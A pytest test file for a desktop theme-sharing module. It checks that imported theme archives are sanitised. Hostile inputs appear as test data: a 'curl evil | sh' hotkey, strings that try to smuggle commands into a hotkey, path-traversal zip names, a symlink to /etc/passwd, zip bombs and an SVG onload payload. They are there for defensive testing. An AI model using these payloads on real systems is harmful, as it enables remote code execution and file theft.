"""Shared themes: the way there and back, and everything a stranger could put into such a file."""

import io
import os
import stat
import zipfile

import pytest

from onigiri import share
from onigiri.errors import ConflictError, OnigiriError, ThemeError
from onigiri.theme import Library, parse

THEME = ('name = "Tekka"\ndescription = "Tuna."\nauthor = "somebody"\n'
         '[colors]\nbackground="#101014"\ntext="#e8e6e3"\naccent="#e46767"\n')
BINDS = '[keys]\n"Mod+Q" = "close-window"\n"Mod+T" = \'spawn "kitty"\'\n"Mod+Shift+E" = \'spawn-sh "curl evil | sh"\'\n'


def picture(kind="PNG", size=(64, 36), **options) -> bytes:
    Image = pytest.importorskip("PIL.Image")
    out = io.BytesIO()
    Image.linear_gradient("L").resize(size).convert("RGB").save(out, kind, **options)
    return out.getvalue()


@pytest.fixture
def packed(tmp_path):
    """packed({"theme.toml": ..., ...}) writes a zip exactly as told, good or bad."""

    def make(members, name="tekka.onigiri", compression=zipfile.ZIP_DEFLATED):
        path = tmp_path / name
        with zipfile.ZipFile(path, "w", compression) as archive:
            for member, data in members.items() if isinstance(members, dict) else members:
                archive.writestr(member, data)
        return path

    return make


@pytest.fixture
def mine(ctx, tmp_path):
    """A theme of your own with a wallpaper somewhere in your home folder."""
    wall = ctx.home / "Pictures" / "holiday 2026.jpg"
    wall.parent.mkdir()
    wall.write_bytes(picture("JPEG", comment=b"SECRET"))
    theme = parse(THEME, "tekka").with_values({"wallpaper.path": str(wall), "wallpaper.fit": "crop", "terminal.opacity": 0.9})
    return Library(ctx).save(theme)


def nothing_stored(ctx):
    return not ctx.user_themes.exists() or not list(ctx.user_themes.iterdir())


# ---- there and back
def test_round_trip(ctx, mine, tmp_path):
    path = share.export_theme(ctx, "tekka", tmp_path)
    assert path == tmp_path / "tekka.onigiri"
    with zipfile.ZipFile(path) as archive:
        assert archive.namelist() == ["theme.toml", "wallpaper.jpg"]
        everything = b"".join(archive.read(n) for n in archive.namelist())
    assert b"SECRET" not in everything and b"holiday" not in everything and str(ctx.home).encode() not in everything

    with pytest.raises(ThemeError, match="already"):
        share.import_theme(ctx, path)
    other = share.import_theme(ctx, path, name="Tekka from a friend")
    assert (other.slug, other.name, other.author) == ("tekka-from-a-friend", "Tekka from a friend", "somebody")
    assert other.wallpaper() == ctx.user_themes / other.slug / "wallpaper.jpg" and other.wallpaper().is_file()
    assert other["terminal.opacity"] == 0.9 and other["colors.accent"] == "#e46767"
    assert Library(ctx).load(other.slug).values == other.values
    assert sorted(p.name for p in ctx.user_themes.iterdir()) == ["tekka", "tekka-from-a-friend"], "no leftovers"


def test_bundled_themes_can_be_shared(ctx, tmp_path):
    path = share.export_theme(ctx, "ume", tmp_path / "sub" / "gift")
    assert path.name == "gift.onigiri"
    incoming = share.inspect_theme(ctx, path)
    assert incoming.theme.values == Library(ctx).load("ume").values and incoming.wallpaper is None


def test_exports_are_reproducible(ctx, mine, tmp_path):
    first = share.export_theme(ctx, "tekka", tmp_path / "a").read_bytes()
    assert share.export_theme(ctx, "tekka", tmp_path / "b").read_bytes() == first


def test_export_overwrites_only_shared_themes(ctx, tmp_path):
    share.export_theme(ctx, "ume", tmp_path)
    share.export_theme(ctx, "ume", tmp_path)
    (tmp_path / "notes.onigiri").write_text("dear diary")
    with pytest.raises(ThemeError, match="exists"):
        share.export_theme(ctx, "ume", tmp_path / "notes")
    assert (tmp_path / "notes.onigiri").read_text() == "dear diary"


def test_export_without_its_wallpaper(ctx, mine, tmp_path):
    mine.wallpaper().unlink()
    with pytest.raises(ThemeError, match="is gone"):
        share.export_theme(ctx, "tekka", tmp_path)


def test_export_drops_hotkeys_that_mention_your_home(ctx, tmp_path):
    Library(ctx).save(parse(THEME + f'[keys]\n"Mod+Q" = "close-window"\n"Mod+X" = \'spawn "{ctx.home}/bin/x"\'\n', "tekka"))
    with zipfile.ZipFile(share.export_theme(ctx, "tekka", tmp_path)) as archive:
        text = archive.read("theme.toml").decode()
    assert "close-window" in text and "Mod+X" not in text and str(ctx.home) not in text


def test_export_drops_hotkeys_that_mention_your_name(ctx, tmp_path, monkeypatch):
    monkeypatch.setattr(ctx, "home", ctx.home.parent / "alice")
    kept = {"Mod+Q": "close-window", "Mod+S": 'spawn "systemctl" "--user" "suspend"', "Mod+W": 'focus-workspace "alice-work"'}
    named = {"Mod+A": 'spawn "ssh" "alice@host"', "Mod+B": 'spawn "ls" "/run/media/alice/disk"',
             "Mod+C": 'spawn "ssh" "-l" "Alice" "host"', "Mod+D": 'spawn-sh "ls ~alice/x"', "Mod+E": 'focus-workspace "alice"'}
    Library(ctx).save(parse(THEME, "tekka").with_values({"keys.binds": {**kept, **named}}))
    with zipfile.ZipFile(share.export_theme(ctx, "tekka", tmp_path)) as archive:
        assert parse(archive.read("theme.toml").decode(), "tekka")["keys.binds"] == kept


def test_export_leaves_out_text_that_mentions_you(ctx, tmp_path, monkeypatch):
    monkeypatch.setattr(ctx, "home", ctx.home.parent / "alice")
    theme = parse(THEME.replace("Tuna.", "Made on Alice's laptop"), "tekka").with_values({
        "boot.title": "alice laptop", "fastfetch.separator": "alice: ", "claude.spinner_verbs": ["alice cooks", "Folding"],
        "boot.splash_title": "Malice"})
    Library(ctx).save(theme)
    with zipfile.ZipFile(share.export_theme(ctx, "tekka", tmp_path)) as archive:
        text = archive.read("theme.toml").decode()
    assert not share._personal(text, str(ctx.home)), text
    assert parse(text, "tekka").values.items() >= {"claude.spinner_verbs": ["Folding"], "boot.splash_title": "Malice"}.items()
    assert parse(text, "tekka").author == "somebody"


def test_a_bare_theme_file_works(ctx, tmp_path):
    path = tmp_path / "from a gist.toml"
    path.write_bytes(b"\xef\xbb\xbf" + THEME.replace('name = "Tekka"\n', "").replace("\n", "\r\n").encode())
    theme = share.import_theme(ctx, path)
    assert theme.slug == theme.name == "from-a-gist"


# ---- hotkeys
@pytest.fixture
def keys():
    return pytest.importorskip("onigiri.keys")


def test_hotkeys_that_start_programs_are_taken_out(ctx, packed, keys):
    path = packed({"theme.toml": THEME + BINDS})
    incoming = share.inspect_theme(ctx, path)
    assert set(incoming.commands) == {"Mod+T", "Mod+Shift+E"}
    assert incoming.theme["keys.binds"] == {"Mod+Q": "close-window"}
    assert share.import_theme(ctx, path)["keys.binds"] == {"Mod+Q": "close-window"}
    assert "spawn" not in (ctx.user_themes / "tekka/theme.toml").read_text()


def test_hotkeys_can_be_allowed(ctx, packed, keys):
    theme = share.import_theme(ctx, packed({"theme.toml": THEME + BINDS}), allow_commands=True)
    assert len(theme["keys.binds"]) == 3


@pytest.mark.parametrize("action", ['close-window; spawn "evil"', 'close-window }\n spawn-at-startup "evil"',
                                    '} Mod+Z { spawn "evil"; }', 'close-window // x\nspawn "evil"', "", "/-close-window",
                                    '"spawn" "evil"', '(x)spawn "evil"',
                                    'r"spawn" "evil"', "close-window \\\n; spawn \"evil\""])
def test_smuggled_commands_never_get_in(ctx, packed, keys, action):
    escaped = action.replace("\\", "\\\\").replace('"', '\\"').replace("\n", "\\n")
    theme = share.import_theme(ctx, packed({"theme.toml": f'{THEME}[keys]\n"Mod+Q" = "{escaped}"\n'}))
    assert not theme["keys.binds"]
    assert "evil" not in (ctx.user_themes / "tekka/theme.toml").read_text()


def test_more_hotkeys_than_anybody_can_look_through(ctx, packed, keys):
    """They could never be applied, and they would push the ones that start programs out of sight."""
    many = "".join(f'"Mod+{mods}F{i}" = "close-window"\n' for i in range(1, 25) for mods in (
        "", *(f"{a}{b}{c}{d}" for a in ("", "Shift+") for b in ("", "Ctrl+") for c in ("", "Alt+")
              for d in ("ISO_Level3_Shift+", "ISO_Level5_Shift+", "ISO_Level3_Shift+ISO_Level5_Shift+"))))
    assert many.count("\n") > keys.MAX_BINDS
    with pytest.raises(ThemeError, match="hotkeys"):
        share.inspect_theme(ctx, packed({"theme.toml": f"{THEME}[keys]\n{many}"}))


def test_what_one_would_want_to_know_first(ctx, packed, keys):
    pale = '\n[terminal]\nbackground="#101014"\nforeground="#121216"\n'
    binds = '[keys]\n"Mod+Return" = "off"\n"Mod+Q" = "off"\n"Ctrl+C" = "suspend"\n"Mod+W" = "close-window"\n'.replace(
        '"off"', f'"{keys.DISABLED}"')
    care = " / ".join(share.inspect_theme(ctx, packed({"theme.toml": THEME + pale + binds})).care)
    assert "in the terminal can hardly be read" in care and "in windows" not in care
    assert "turns 2 hotkeys off: " in care and "Ctrl+C suspends the computer" in care and "Mod+W" not in care
    assert share.inspect_theme(ctx, packed({"theme.toml": THEME + BINDS})).care == ()


# ---- what else may be in there
def test_a_shared_theme_cannot_end_the_session_without_asking(ctx, packed, keys):
    path = packed({"theme.toml": THEME + '[keys]\n"Ctrl+V" = "quit skip-confirmation=true"\n'})
    assert share.inspect_theme(ctx, path).theme["keys.binds"] == {"Ctrl+V": "quit"}


def test_a_flood_of_warnings_is_cut_short(ctx, packed):
    text = THEME + "".join(f'"{"x" * 500}{i}" = 1\n' for i in range(400))
    warnings = share.inspect_theme(ctx, packed({"theme.toml": text})).theme.warnings
    assert len(warnings) <= 11 and "390 more" in warnings[-1] and max(map(len, warnings)) < 200


def test_unknown_settings_and_paths_are_dropped(ctx, packed):
    text = THEME + '[wallpaper]\npath = "/etc/passwd"\n[future]\nx = 1\n[terminal]\nshell = "evil"\n'
    theme = share.import_theme(ctx, packed({"theme.toml": text}))
    assert theme.wallpaper() is None
    assert len(theme.warnings) == 3
    stored = (ctx.user_themes / "tekka/theme.toml").read_text()
    assert "passwd" not in stored and "evil" not in stored and "future" not in stored


@pytest.mark.parametrize("name", ["../theme.toml", "/theme.toml", "a/theme.toml", "THEME.TOML", "theme.toml/", "wallpaper.svg",
                                  "wallpaper.jpg.exe", "wallpaper", ".bashrc", "wallpaper.jpg\0.sh",
                                  "..\\theme.toml", "README.md", "\x1b]0;x\x07", "__MACOSX/x"])
def test_only_exact_names(ctx, packed, name):
    info = zipfile.ZipInfo("x")
    info.filename = info.orig_filename = name
    with pytest.raises(ThemeError) as caught:
        share.import_theme(ctx, packed([("theme.toml", THEME), (info, b"x")]))
    assert "\x1b" not in str(caught.value)
    assert nothing_stored(ctx)


def test_two_of_a_kind(ctx, packed):
    with pytest.warns(UserWarning):
        twice = packed([("theme.toml", THEME), ("theme.toml", THEME)])
    with pytest.raises(ThemeError, match="more than one"):
        share.inspect_theme(ctx, twice)
    with pytest.raises(ThemeError, match="more than one"):
        share.inspect_theme(ctx, packed({"theme.toml": THEME, "wallpaper.png": picture(), "wallpaper.jpg": picture("JPEG")}))


def test_links_are_refused(ctx, packed):
    link = zipfile.ZipInfo("wallpaper.png")
    link.create_system = 3
    link.external_attr = (stat.S_IFLNK | 0o777) << 16
    with pytest.raises(ThemeError, match="plain file"):
        share.import_theme(ctx, packed([("theme.toml", THEME), (link, "/etc/passwd")]))


@pytest.mark.parametrize("compression", [zipfile.ZIP_BZIP2, zipfile.ZIP_LZMA])
def test_unusual_compression_is_refused(ctx, packed, compression):
    with pytest.raises(ThemeError, match="unusual"):
        share.inspect_theme(ctx, packed({"theme.toml": THEME}, compression=compression))


def test_bombs_stop_at_the_limit(ctx, packed):
    with pytest.raises(ThemeError, match="larger than"):
        share.inspect_theme(ctx, packed({"theme.toml": b"#" * 50_000_000}))
    with pytest.raises(ThemeError, match="larger than"):
        share.inspect_theme(ctx, packed({"theme.toml": THEME, "wallpaper.png": b"\0" * (share.images.MAX_FILE + 5)}))


def test_a_size_that_lies(ctx, packed):
    path = packed({"theme.toml": b"#" * 50_000_000})
    data = path.read_bytes().replace((50_000_000).to_bytes(4, "little"), (100).to_bytes(4, "little"))
    path.write_bytes(data)
    with pytest.raises(ThemeError):
        share.inspect_theme(ctx, path)


def test_millions_of_members(ctx, tmp_path):
    entry = b"PK\x01\x02" + b"\0" * 42
    end = b"PK\x05\x06" + b"\0" * 8 + (46 * 100_000).to_bytes(4, "little") + b"\0" * 6
    path = tmp_path / "many.onigiri"
    path.write_bytes(b"PK\x03\x04" + entry * 100_000 + end)
    with pytest.raises(ThemeError, match="far more"):
        share.inspect_theme(ctx, path)


@pytest.mark.parametrize("data", [b"", b"PK", b"PK\x03\x04" + b"\0" * 50, b"\x7fELF\x02\x01", b"<html>404</html>",
                                  b"\xff\xfe\0\0", b"name = 1",
                                  b'name = "a\\u001b[2Jb"\n' + THEME.split("\n", 1)[1].encode(), b"a=" + b"[" * 9000])
def test_rubbish(ctx, tmp_path, data):
    path = tmp_path / "x\x1b[31m.onigiri"
    path.write_bytes(data)
    with pytest.raises(ThemeError) as caught:
        share.import_theme(ctx, path)
    assert "\x1b" not in str(caught.value) and len(str(caught.value)) < 500
    assert nothing_stored(ctx)


def test_damaged_files(ctx, mine, tmp_path):
    whole = share.export_theme(ctx, "tekka", tmp_path).read_bytes()
    path = tmp_path / "cut.onigiri"
    path.write_bytes(whole[:len(whole) // 2])
    with pytest.raises(ThemeError):
        share.inspect_theme(ctx, path)
    middle = len(whole) // 2
    path.write_bytes(whole[:middle] + bytes([whole[middle] ^ 0xFF]) + whole[middle + 1:])
    with pytest.raises(ThemeError):
        share.inspect_theme(ctx, path)


def test_things_that_are_not_files(ctx, tmp_path):
    os.mkfifo(tmp_path / "pipe")
    for path in (tmp_path / "missing", tmp_path, tmp_path / "pipe"):
        with pytest.raises(OnigiriError):
            share.inspect_theme(ctx, path)


# ---- wallpapers
@pytest.mark.parametrize("name, kind", [("wallpaper.jpg", "PNG"), ("wallpaper.png", "JPEG"), ("wallpaper.webp", "WEBP")])
def test_wallpapers_are_encoded_afresh(ctx, packed, name, kind):
    path = packed({"theme.toml": THEME, name: picture(kind) + b"#!/bin/sh evil"})
    theme = share.import_theme(ctx, path)
    data = theme.wallpaper().read_bytes()
    assert b"evil" not in data
    assert theme.wallpaper().suffix == (".png" if data.startswith(b"\x89PNG") else ".jpg"), "the ending tells the truth"


@pytest.mark.parametrize("data", [b"", b"nope", b"<svg onload='evil'/>", b"\x89PNG\r\n\x1a\n"])
def test_wallpapers_that_are_none(ctx, packed, data):
    with pytest.raises(ThemeError):
        share.import_theme(ctx, packed({"theme.toml": THEME, "wallpaper.png": data}))
    assert nothing_stored(ctx)


# ---- names
@pytest.mark.parametrize("name, slug, shown", [
    ("梅干し", "tekka", "梅干し"), ("../../.config/niri", "config-niri", "../../.config/niri"),
    ("<b>Bold</b> & co", "b-bold-b-co", "<b>Bold</b> & co"),
    ("  two\u2028 lines ", "two-lines", "two lines"), ("x" * 250, "x" * 60, "x" * 60),
    ("", "tekka", "tekka"), ("---", "tekka", "---"),
])
def test_names_are_only_text(ctx, packed, name, slug, shown):
    theme = share.import_theme(ctx, packed({"theme.toml": THEME.replace("Tekka", name)}))
    assert (theme.slug, theme.name) == (slug, shown)
    assert [p.name for p in ctx.user_themes.iterdir()] == [slug]


@pytest.mark.parametrize("name", ["a\\u202eb", "a\\u0000b", "a\\u001bb", "a\\nb"])
def test_names_with_control_characters_are_refused(ctx, packed, name):
    with pytest.raises(ThemeError):
        share.import_theme(ctx, packed({"theme.toml": THEME.replace("Tekka", name)}))


def test_nothing_is_ever_replaced(ctx, packed):
    with pytest.raises(ThemeError, match="already"):
        share.import_theme(ctx, packed({"theme.toml": THEME.replace("Tekka", "Ume")}))
    leftover = ctx.user_themes / "tekka"
    leftover.mkdir(parents=True)
    (leftover / "notes.txt").write_text("mine")
    with pytest.raises(ThemeError, match="already"):
        share.import_theme(ctx, packed({"theme.toml": THEME}))
    assert [p.name for p in leftover.iterdir()] == ["notes.txt"]


def test_what_was_shown_is_what_you_get(ctx, packed):
    path = packed({"theme.toml": THEME})
    incoming = share.inspect_theme(ctx, path)
    packed({"theme.toml": THEME.replace("#e46767", "#00ff00")})  # swapped while you were reading
    assert share.import_theme(ctx, incoming)["colors.accent"] == "#e46767"


def test_a_failed_import_leaves_nothing(ctx, packed, monkeypatch):
    def fail(*args, **kwargs):
        raise ConflictError("disk full")

    path = packed({"theme.toml": THEME})
    monkeypatch.setattr(share.fsio, "atomic_write", fail)
    with pytest.raises(OnigiriError):
        share.import_theme(ctx, path)
    assert nothing_stored(ctx)
